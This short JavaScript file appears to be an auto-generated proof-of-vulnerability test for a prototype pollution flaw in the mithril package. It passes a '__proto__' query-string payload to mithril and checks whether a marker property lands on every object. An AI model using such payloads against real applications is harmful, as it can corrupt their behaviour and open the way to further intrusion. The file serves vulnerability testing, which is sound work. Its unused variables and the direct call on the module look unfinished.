// Auto-generated PoV skeleton for disp_GHSA-c3px-v9c7-m734 (CWE-1321)
// Package: mithril
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key '__proto__'
const target = require('mithril');

// _payload is pre-built for the '__proto__' attack vector.
// JSON.parse forces __proto__ to stay as an own property
const _target = {};
const _payload = JSON.parse('{"__proto__": {"_dt_2ff95d3a": true}}') ;

// target('a=b&__proto__[_dt_2ff95d3a]=true');
try {
    target('a=b&__proto__[_dt_2ff95d3a]=true');
} catch (e) {}

if (({})._dt_2ff95d3a === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}